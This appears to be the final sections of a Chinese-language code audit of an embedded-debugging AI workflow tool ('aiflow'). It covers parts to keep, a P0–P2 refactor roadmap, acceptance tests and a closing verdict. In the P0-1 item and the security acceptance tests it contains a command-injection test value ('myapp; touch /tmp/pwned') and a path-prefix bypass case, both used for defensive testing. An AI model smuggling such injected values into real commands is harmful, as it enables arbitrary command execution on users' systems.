1. **`policy.py` 的 Explicit Deny 模型**：硬编码底线（dangerous pattern、force push、protected branch）在 store 加载之前返回 deny，项目/全局规则无法覆盖。这与 AWS IAM 的最佳实践一致。**唯一需要补的是 `source_path` 校验（结论 O）和 `ssh_run` 的 `ask` 不阻断（结论 AG），但模型本身不动。**
2. **`state._connect` 的 SQLite 配置**：WAL + `busy_timeout=5000` + `BEGIN IMMEDIATE` 用于原子 SELECT-then-write，`acquire_lock`/`claim_task` 的 UPSERT 语义正确。**这一层是扎实的，不要为了"更高级的锁"而推翻它。**
3. **`result.py` 的统一返回结构**：`ToolResult` 的 `status`/`errors`/`policy_decision`/`next_actions` 设计，与 MCP 的错误恢复语义对齐。**这是好的契约，只需要补齐 `workflow` 错误类型（R3-5）。**
4. **`workflow_engine` 的节点自注册机制**：`@register_node` + YAML 声明节点链，`build_ninja.py` 证明了"新增 adapter 只加文件不改核心"的扩展性目标可以达成。**这是正确的架构方向。**
5. **`redact.py` 的内置密钥规则**：Bearer/AWS/GitHub/JWT 的覆盖是完整的，且"alias 优先"的设计是合理的。**只需补"alias 替换后重新扫描 hits"（结论 Q）。**
6. **`skill.py` 的 prompt 外置**：`skills/<name>/prompt.md` 的加载机制是正确的，`analyze_crash` 和 `propose_fix` 的 prompt 质量也高。**只需强化 `classify_symptom` 的 prompt（结论 AR）。**
7. **`gate.py` 的 6 种 gate_type 定义**：类型本身是好的，问题在节点层滥用。**保留类型定义，修节点层的使用（结论 AP）。**
8. **`textio.read_text_fallback` 的编码回退哲学**："严格解码不吞坏字节"是正确的，`GBK` 的模糊性只需加防护（R4-6），不需推翻。

---

## 五、重构路线图（分三批，按依赖顺序）

### 批次 P0：安全与正确性（重启前必须完成）

**这一批的共同特征：不修就会导致设备损坏、代码污染、或安全漏洞。它们之间没有依赖，可以并行。**

| # | 动作 | 对应结论 | 验收标准 |
|---|---|---|---|
| P0-1 | `gdb_attach` 的 `process_name` 用 `shlex.quote`，或改为 `bash -c '...' -- process_name` 传参 | AD | 输入 `myapp; touch /tmp/pwned` 后 `/tmp/pwned` 不存在 |
| P0-2 | `scp_put` 的两处 `startswith` 改为 `Path.is_relative_to()`（或 `PurePosixPath` 组件比较） | AE | `remote_dst=/opt/app_backup/x` 时拒绝（`target_dir=/opt/app`） |
| P0-3 | `apply_patch` 失败路径也返回 `backup_dir`/`backup_manifest`/`side_effects_started`；`_restore_applied_backup` 改为检查 `side_effects_started` 而非 `ok` | AJ | 模拟 `git apply` 中途失败后，工作区文件内容与 patch 前一致 |
| P0-4 | `text_patch.apply_unified_diff` 改为"全部 hunk 成功后原子替换"或显式产出 partial 报告 | L | 多文件 patch 第 2 个文件失败时，第 1 个文件不被写入 |
| P0-5 | `deploy_ssh` 改为 scp 到同目录临时文件 + `ssh remote mv -f` | X | 目标进程运行中部署时，二进制被原子替换，不出现 "Text file busy" |
| P0-6 | `init` 删除 `.gitignore` 追加逻辑；`doctor` 删除 `pip config set` 调用 | AS/AT | `aiflow init .` 后 `git status` 干净；`aiflow doctor` 后 `~/.config/pip/pip.conf` 未变 |
| P0-7 | `retry_counts` 的 key 改为 `(target, retry_kind)`，`verify` 用独立计数键 | AK | build 失败 2 次后 verify 失败，verify 仍能触发 2 次重试 |
| P0-8 | `mcu_debug_crash.yaml` 的 `collect_physical` 移到 `verify` 之后 | AU | MCU 链在 analyze 之后不弹物理证据 gate |

### 批次 P1：核心承诺接线（第一轮迭代）

**这一批的共同特征：它们不是"bug"，而是"文档承诺了但代码没执行"的功能。不修就不会崩溃，但产品价值打折扣。**

| # | 动作 | 对应结论 |
|---|---|---|
| P1-1 | token 预算完全接线：`generate_breakpoint_script`/`collect_physical` 也调 `update_task(token_used_delta=...)`；`runner` 在 `merged.update(delta)` 后统一读取 `delta.get("token_used_delta")` | G/R3-6 |
| P1-2 | `run_workflow_sync` 启动心跳线程，每 `lease_minutes/3` 调 `state.heartbeat`；注意 SQLite 连接不能跨线程，需新开连接 | H |
| P1-3 | `fn(merged)` 用线程 + `join(timeout)` 包装，超时标 `failed` + `timeout` 错误类型 | I |
| P1-4 | `classify_symptom` 增加 schema 校验（tags 必须是允许枚举子集）+ validate-repair-retry（首次 JSON 失败时附解析错误重试一次） | W |
| P1-5 | `skills/classify_symptom/prompt.md` 增加"多标签全部列出"和"不确定时返回 unknown"的显式规则 | AR |
| P1-6 | `indexer._chunk_code_file` 升级为函数边界启发式（按 `{...}` 大括号匹配），或接入 tree-sitter；至少在 C/C++ 上不用固定 50 行 | T |
| P1-7 | `embedder.get_model()` 改为模块级单例缓存（`_MODEL_CACHE`） | R |
| P1-8 | `runner.submit_gate` 调用 `gate.validate_answer`，失败则拒绝，不修改状态 | R4-4 |
| P1-9 | `gate_type` 语义化：`collect_physical` 用 `hardware_anomaly`（扩展 `_REQUIRED_EXTRA_KEYS`），`user_execute_script` 用 `hardware_anomaly` 或新增 `script_execution` | AP |
| P1-10 | `runner.start_workflow` 在创建任务前调 `workflow_requires`，校验 `profile.type` 和 `profile_fields` | AX |
| P1-11 | `daemon_loop` 的 `except Exception: pass` 改为记录到日志/state；`recover_on_startup` 用 `retry_count` 限制恢复次数 | A/R3-4 |
| P1-12 | `retrieve.py` 的 RAG fallback 把 `rag_r.errors` 和异常信息附加到 `warnings` | S |
| P1-13 | `debug_jlink.run_jlink_script` 检查 `returncode`，非零则 `make_failure`；`get_default_script` 在 `jlink_device` 缺失时不静默回退到 `.uvprojx` 的 `<Device>`，而是提示用户配置 | AF/R7-4 |
| P1-14 | 所有工具的失败信息携带"可恢复建议"：如 `start_workflow` 失败时列出可用 workflow，`build` 失败时结构化 `errors` 列表 | K/R3-5 |

### 批次 P2：一致性与可维护性（常规迭代）

| # | 动作 | 对应结论 |
|---|---|---|
| P2-1 | 删除 `locks.py`（或重新导出 `state` 的锁函数并标注）；删除 `graphs/git_merge.py` 死代码 | N/AV |
| P2-2 | `_SELECT_RULES` / `_STATE_SUMMARIZERS` 移到 workflow YAML 的 `selection`/`summary_fields` 段 | J |
| P2-3 | `init._WRITE_HINTS`/`_READONLY_HINTS`/`_detect_project_type` 保留为默认启发式，但允许 `profile.scan_hints` 覆盖；文档声明"启发式非硬编码" | AW |
| P2-4 | `DeployAdapter.artifact` 语义统一：要么从基类移除，要么在基类 docstring 明确"仅部分 adapter 生效" | AB |
| P2-5 | MCP 工具按 namespace 分组（利用已有的 `AIFLOW_MCP_NAMESPACE`） | C |
| P2-6 | `_get_api_key` 只读 `DEEPSEEK_API_KEY`，不跨供应商复用 `ANTHROPIC_AUTH_TOKEN` | U |
| P2-7 | `install.sh` 默认 `EXTRAS="core,dev"`，`rag` 通过 `--with-rag` 显式启用 | AZ |
| P2-8 | `DoctorReport` 增加 `info` 状态，`env_*` 用 `info` 不计入 `ok` | AY |
| P2-9 | `LanceDB` 索引改为 `merge_insert` 增量更新，或"临时表 + 原子重命名" | V |
| P2-10 | `generate_breakpoint_script` 的 `snippets` 从 `retrieved["results"]` 拼接；`analyze_crash_logs` 增加独立 `evidence` 参数，evidence 用 `<untrusted_data source="evidence">` 包裹 | AL/AN |
| P2-11 | `collect_evidence` 的自动救场信息写入 `collect.serial_fallback` 结构化字段，不拼进 `logs_text` | AO |
| P2-12 | `redact()` 在 alias 替换后对原始文本单独扫描一次内置规则，确保 `hits` 完整 | Q |
| P2-13 | `git_merge` 的 `ai_suggest` 要么实现（LLM 生成建议），要么从选项移除 | AQ |
| P2-14 | `graphs/git_merge.py` 删除后，补 `workflows/git_merge.yaml` 或从 `_SELECT_RULES` 移除 `git_merge` | AV |
| P2-15 | `mcu-generic` 要么在 `_detect_project_type` 增加识别，要么从 `requires` 移除 | BA |
| P2-16 | `install.sh` 的 `PIP_INDEX_URL` 覆盖打印提示，或改为 `pip install -i` 参数 | R9-7 |

---

## 六、如果只做三件事

如果重启后资源有限，只能做三件事，按此顺序：

**第一件：修 P0 的 8 条。** 理由：它们会导致设备损坏、代码污染、安全漏洞。任何一条在真实用户场景触发，都会摧毁产品信任。这一批的工作量估计 2–3 天，收益是"产品可用"。

**第二件：把 token 预算完全接线（P1-1）+ 修 retry 串扰（P0-7）。** 理由：token 经济学是 aiflow 相对于 CC+DS 的核心差异化（`VISION.md` §1.1 明确把它列为 aiflow 存在的理由之一），当前是"声明了但没接线"，修好它才能证明"aiflow 比直接用 CC 更省"这个卖点。工作量 1 天，收益是"核心卖点成立"。

**第三件：把无痕承诺在代码层面立为硬约束（P0-6）+ 在 CI 加一条断言。** 理由：无痕是 aiflow 与所有其他嵌入式工具的根本区别，它现在是"文档承诺，代码可以违背"。修完 P0-6 后，加一条测试：运行 `aiflow init . && aiflow doctor` 后，`git status --porcelain` 必须为空。这条测试会让未来任何"顺手改用户文件"的提交立刻失败。工作量半天，收益是"无痕承诺永久可验证"。

---

## 七、验收标准（怎么知道修好了）

修复不是"代码改了就算"，而是"行为可验证"。建议为以下每一条建立测试：

**无痕验收**
- `aiflow init .` 后 `git status --porcelain` 为空（不修改 `.gitignore`，不创建 `.aiflow/`）
- `aiflow doctor` 后 `~/.config/pip/pip.conf` 的 mtime 不变
- `aiflow clean --purge` 只删除 `data/` 和 `~/.claude.json` 中的注册项，不触碰项目目录

**副作用幂等验收**
- 模拟 `apply_patch` 在 `git apply` 中途失败（磁盘满/权限），工作区文件内容与 patch 前一致
- 模拟多文件 patch 第 2 个文件失败，第 1 个文件不被写入
- 模拟 `deploy_ssh` 在 scp 中途失败，目标板上的旧二进制仍可执行

**token 预算验收**
- 一个包含 `classify_symptom` + `analyze_crash` + `propose_fix` + `generate_jlink_script` + `collect_physical` 的完整链路跑完后，`tasks.token_used` 等于各节点 LLM 调用的 `tokens_used` 之和
- 设置 `token_budget=1000` 后，链路在超预算时触发 `g-token-budget` gate

**安全验收**
- `gdb_attach(process_name="myapp; touch /tmp/pwned")` 后 `/tmp/pwned` 不存在
- `scp_put(remote_dst="/opt/app_backup/x")` 在 `target_dir="/opt/app"` 时返回 `workspace_denied`
- `ssh_run` 在 `policy.action == "ask"` 时返回 `policy_denied`，不执行命令

**契约验收**
- `submit_gate` 收到 `{"value": "foobar"}` 时返回 `make_failure`，状态不变
- `start_workflow` 在 `profile.type` 不匹配 `workflow.requires.project_type` 时返回 `env` 错误，不创建任务
- `vision.analyze_image` 在 `image_kind="oscilloscope"` 且 `question` 含"频率"时，`evidence_quality` 不为 `conclusive`

**认知层验收**
- `classify_symptom` 在 LLM 返回非法标签时，`tags` 被过滤为合法子集，且 `warnings` 记录被过滤的标签
- `retrieve_context` 在 RAG 不可用时，返回 `warnings: ["rag_fallback_error: ..."]`，而不是空成功

---

## 八、最后的判断：这个项目值得救

九轮审计记录了约 90 条缺陷，但**没有一条是"架构方向错了"**。逐条看：

- 分层是对的（交互/编排/认知/执行/安全五层）；
- Explicit Deny 的安全模型是对的；
- 节点自注册 + YAML 声明工作流的扩展机制是对的；
- MCP + CLI 双入口共用一套代码是对的；
- prompt 外置到 `skills/` 是对的；
- 统一 `ToolResult` 返回结构是对的。

问题全部集中在**"承诺与执行的差距"**和**"副作用边界的细节"**。这两类问题都是可以通过工程纪律修复的，不需要推倒重来。

**aiflow 的真正价值在于它敢于承诺"无痕"、"防硬编码"、"确定性优先"这些其他工具不敢承诺的东西。** 这些承诺是对的，只是兑现得还不完整。修完 P0 和 P1，aiflow 就能从"一个好想法"变成"一个可信赖的工具"。

**建议的重启节奏**：先做 P0（2–3 天，不求完美，求安全），再在 CI 加无痕断言和副作用幂等测试（半天，把承诺立为约束），然后做 P1 的 14 条（1–2 周），最后把 P2 排进常规迭代。不要试图一次性修完所有 P2——它们是"可维护性债"，不影响产品可用，但影响贡献者体验。

**审计结束。**

